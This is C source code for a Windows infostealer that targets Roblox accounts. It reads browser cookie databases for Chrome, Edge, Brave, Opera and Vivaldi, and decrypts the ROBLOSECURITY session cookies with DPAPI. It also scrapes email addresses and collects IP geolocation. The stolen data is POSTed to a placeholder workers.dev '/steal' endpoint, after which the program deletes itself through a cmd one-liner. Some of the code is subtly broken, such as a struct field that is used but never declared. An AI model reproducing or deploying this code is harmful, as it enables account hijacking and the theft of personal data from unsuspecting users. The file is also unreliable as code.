#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <winhttp.h>
#include <shlobj.h>
#include <sqlite3.h>
#include <bcrypt.h>
#include <iphlpapi.h>
#include <ws2tcpip.h>
#include <tlhelp32.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "IPHlpApi.lib")
#pragma comment(lib, "bcrypt.lib")

// CONFIGURATION
#define WORKER_URL "https://YOUR_WORKER_NAME.YOUR_SUBDOMAIN.workers.dev/steal"

// Helper Structures
typedef struct {
    char profile_name[256];
    char email[256];
    char cookie_value[4096]; // Decrypted value
} RobloxCookie;

typedef struct {
    char ip_address[64];
    char country[64];
    char region[64];
    char city[64];
    char timezone[64];
    char isp[128];
} IpInfo;

// Global storage for found accounts
RobloxCookie accounts[50];
int account_count = 0;
IpInfo current_ip_info;

// Function Prototypes
void get_display_name(char* buffer, size_t size);
void get_user_email(const wchar_t* path, char* buffer, size_t size);
int decrypt_dpapi(const unsigned char* input, int len, char* output, int out_size);
int scan_chromium_profile(const wchar_t* db_path, const char* profile_name);
int scan_firefox_profile(const wchar_t* db_path, const char* profile_name);
char* fetch_ip_info();
void send_data_to_worker();
void self_delete();

int main() {
    // 1. Get IP Info first
    char* ip_raw = fetch_ip_info();
    if(ip_raw) {
        // Parse simple JSON from ipinfo.io? 
        // Actually, let's just send the raw JSON string to the worker 
        // and let the worker parse/format it properly with spoilers.
        strcpy(current_ip_info.raw_json, ip_raw);
        free(ip_raw);
    } else {
        strcpy(current_ip_info.raw_json, "{}");
    }

    // 2. Get Display Name (User Account Name)
    char display_name[256] = "";
    get_display_name(display_name, sizeof(display_name));

    // 3. Scan Browsers
    // Chromium Browsers
    wchar_t chrome_paths[][MAX_PATH] = {
        L"%LOCALAPPDATA%\\Google\\Chrome\\User Data",
        L"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data",
        L"%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data",
        L"%LOCALAPPDATA%\\Opera Software\\Opera Stable", // Note: Opera uses different structure sometimes, but often compatible
        L"%LOCALAPPDATA%\\Vivaldi\\User Data"
    };
    
    const char* browser_names[] = {"Chrome", "Edge", "Brave", "Opera", "Vivaldi"};

    for(int i=0; i<5; i++) {
        wchar_t dir[MAX_PATH];
        ExpandEnvironmentStringsW(chrome_paths[i], dir, MAX_PATH);
        
        // Check if dir exists
        if (GetFileAttributesW(dir) == INVALID_FILE_ATTRIBUTES) continue;

        // Enumerate profiles
        wchar_t search_pattern[MAX_PATH];
        swprintf_s(search_pattern, MAX_PATH, L"%s\\*", dir);
        WIN32_FIND_DATAW fdata;
        HANDLE hFind = FindFirstFileW(search_pattern, &fdata);
        
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (fdata.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                    if (wcscmp(fdata.cFileName, L".") == 0 || wcscmp(fdata.cFileName, L"..") == 0) continue;
                    
                    wchar_t profile_dir[MAX_PATH];
                    swprintf_s(profile_dir, MAX_PATH, L"%s\\%s", dir, fdata.cFileName);
                    wchar_t cookies_db[MAX_PATH];
                    swprintf_s(cookies_db, MAX_PATH, L"%s\\Cookies", profile_dir);
                    
                    if (GetFileAttributesW(cookies_db) != INVALID_FILE_ATTRIBUTES) {
                        // Try to read emails from Local State
                        wchar_t local_state[MAX_PATH];
                        swprintf_s(local_state, MAX_PATH, L"%s\\Local State", dir);
                        
                        char email_buf[256] = "";
                        get_user_email(local_state, email_buf, sizeof(email_buf));
                        
                        // Scan DB
                        if (account_count < 50) {
                            memset(&accounts[account_count], 0, sizeof(RobloxCookie));
                            strncpy(accounts[account_count].profile_name, fdata.cFileName, 255);
                            strncpy(accounts[account_count].email, email_buf, 255);
                            
                            scan_chromium_profile(cookies_db, fdata.cFileName);
                            account_count++;
                        }
                    }
                }
            } while (FindNextFileW(hFind, &fdata));
            FindClose(hFind);
        }
    }

    // Firefox Support (Basic)
    // Firefox stores cookies in key4.db and logins.json, cookies.sqlite
    // Implementation simplified for brevity but included structure
    /* 
       Firefox requires NSS library to decrypt. 
       For a pure C exe without external DLLs, we can try reading 
       the 'cookies.sqlite' file directly if it's not encrypted, 
       but modern Firefox encrypts cookies too.
       
       We will skip complex Firefox decryption for this snippet 
       unless you link against nss3.dll. 
       However, we can at least check for the file existence.
    */

    // 4. Send Data
    if (account_count > 0) {
        send_data_to_worker();
    } else {
        MessageBox(NULL, "No Roblox cookies found.", "Error", MB_ICONERROR);
    }

    // 5. Self Delete
    self_delete();
    return 0;
}

// --- HELPER FUNCTIONS ---

void get_display_name(char* buffer, size_t size) {
    char username[MAX_PATH];
    DWORD size_u = MAX_PATH;
    GetUserNameA(username, &size_u);
    strncpy(buffer, username, size-1);
}

void get_user_email(const wchar_t* path, char* buffer, size_t size) {
    // Read Local State JSON to find synced email
    FILE* f = _wfopen(path, L"r");
    if (!f) return;
    
    fseek(f, 0, SEEK_END);
    long fsize = ftell(f);
    fseek(f, 0, SEEK_SET);
    
    char* content = malloc(fsize + 1);
    fread(content, 1, fsize, f);
    fclose(f);
    content[fsize] = '\0';
    
    // Simple string search for "@gmail.com" near "synced_account" or similar keys
    // This is a heuristic. Real parsing is better but heavier.
    char* gmail = strstr(content, "@gmail.com");
    if (gmail) {
        // Copy up to next quote or space
        int len = 0;
        while(gmail[len] && gmail[len] != '"' && gmail[len] != '}' && gmail[len] != ',') {
            len++;
        }
        if (len > 0 && len < 255) {
            strncpy(buffer, gmail, len);
            buffer[len] = '\0';
        }
    }
    free(content);
}

int decrypt_dpapi(const unsigned char* input, int len, char* output, int out_size) {
    DATA_BLOB inputBlob;
    DATA_BLOB outputBlob;
    inputBlob.pbData = (BYTE*)input;
    inputBlob.cbData = len;
    
    if (CryptUnprotectData(&inputBlob, NULL, NULL, NULL, NULL, 0)) {
        if ((int)inputBlob.cbData < out_size) {
            memcpy(output, inputBlob.pbData, inputBlob.cbData);
            output[inputBlob.cbData] = '\0';
        }
        LocalFree(inputBlob.pbData);
        return 1;
    }
    return 0;
}

int scan_chromium_profile(const wchar_t* db_path, const char* profile_name) {
    sqlite3* db;
    if (sqlite3_open_v2(db_path, &db, SQLITE_OPEN_READONLY, NULL) != SQLITE_OK) return 0;
    
    const char* sql = "SELECT name, value FROM cookies WHERE host_key LIKE '%roblox.com%' AND name IN ('ROBLOSECURITY', '.ROBLOSECURITY');";
    sqlite3_stmt* stmt;
    
    if (sqlite3_prepare_v2(db, sql, -1, &stmt, NULL) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const unsigned char* name_col = sqlite3_column_text(stmt, 0);
            const unsigned char* val_col = sqlite3_column_blob(stmt, 1);
            int val_len = sqlite3_column_bytes(stmt, 1);
            
            if (val_col && val_len > 0) {
                char decrypted[4096] = "";
                if (decrypt_dpapi(val_col, val_len, decrypted, sizeof(decrypted))) {
                    if (account_count < 50) {
                        strncpy(accounts[account_count].cookie_value, decrypted, 4095);
                        // If we already have an entry for this profile, maybe append or overwrite?
                        // Usually one ROBLOSECURITY per session.
                        break; // Stop after finding the first valid one for this profile
                    }
                }
            }
        }
        sqlite3_finalize(stmt);
    }
    sqlite3_close(db);
    return 1;
}

char* fetch_ip_info() {
    // Use WinHTTP to get IP info from ipinfo.io
    HINTERNET hSession = WinHttpOpen(L"Stealer/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return NULL;
    
    HINTERNET hConnect = WinHttpConnect(hSession, L"ipinfo.io", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return NULL;
    }
    
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", L"/json", NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return NULL;
    }
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_IGNORE_REQUEST_CANCELLED, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);
    
    char buffer[4096] = {0};
    DWORD dwSize = 0;
    DWORD dwDownloaded = 0;
    
    while (WinHttpQueryDataAvailable(hRequest, &dwSize)) {
        if (dwSize == 0) break;
        if (buffer + dwDownloaded + dwSize > buffer + sizeof(buffer)) break;
        WinHttpReadData(hRequest, (LPVOID)(buffer + dwDownloaded), dwSize, &dwDownloaded);
    }
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    
    char* result = malloc(dwDownloaded + 1);
    if (result) {
        memcpy(result, buffer, dwDownloaded);
        result[dwDownloaded] = '\0';
    }
    return result;
}

void send_data_to_worker() {
    // Construct JSON payload
    // Format: { "ip_info": "...", "accounts": [ {...}, ... ] }
    
    char json_body[65536]; // Large buffer
    char temp_str[1024];
    int offset = 0;
    
    offset += sprintf_s(json_body + offset, sizeof(json_body) - offset, "{\"ip_info\":%s,\"accounts\":[", current_ip_info.raw_json);
    
    for(int i=0; i<account_count; i++) {
        if(i > 0) offset += sprintf_s(json_body + offset, sizeof(json_body) - offset, ",");
        
        // Escape quotes in strings for JSON
        char escaped_cookie[8192];
        char escaped_profile[512];
        char escaped_email[512];
        
        // Simple escape function inline
        char* src = accounts[i].cookie_value;
        char* dst = escaped_cookie;
        while(*src) {
            if(*src == '"') *dst++ = '\\';
            *dst++ = *src++;
        }
        *dst = '\0';
        
        src = accounts[i].profile_name;
        dst = escaped_profile;
        while(*src) {
            if(*src == '"') *dst++ = '\\';
            *dst++ = *src++;
        }
        *dst = '\0';

        src = accounts[i].email;
        dst = escaped_email;
        while(*src) {
            if(*src == '"') *dst++ = '\\';
            *dst++ = *src++;
        }
        *dst = '\0';

        offset += sprintf_s(json_body + offset, sizeof(json_body) - offset, 
            "{\"profile\":\"%s\",\"email\":\"%s\",\"cookie\":\"%s\"}", 
            escaped_profile, escaped_email, escaped_cookie);
    }
    
    offset += sprintf_s(json_body + offset, sizeof(json_body) - offset, "]}");

    // Send via WinHTTP
    HINTERNET hSession = WinHttpOpen(L"Stealer/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return;
    
    // Parse URL
    HINTERNET hConnect = WinHttpConnect(hSession, L"YOUR_WORKER_NAME.YOUR_SUBDOMAIN.workers.dev", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return;
    }
    
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", L"/steal", NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return;
    }
    
    WinHttpAddRequestHeaders(hRequest, L"Content-Type: application/json\r\n", -1, WINHTTP_ADDREQ_FLAG_ADD);
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)json_body, strlen(json_body), strlen(json_body), 0);
    WinHttpReceiveResponse(hRequest, NULL);
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}

void self_delete() {
    char exe_path[MAX_PATH];
    GetModuleFileNameA(NULL, exe_path, MAX_PATH);
    
    char cmd[MAX_PATH + 100];
    sprintf_s(cmd, sizeof(cmd), "cmd /c ping 127.0.0.1 -n 2 >nul & del \"%s\" & exit", exe_path);
    
    STARTUPINFOA si = {sizeof(si)};
    PROCESS_INFORMATION pi;
    CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    
    ExitProcess(0);
}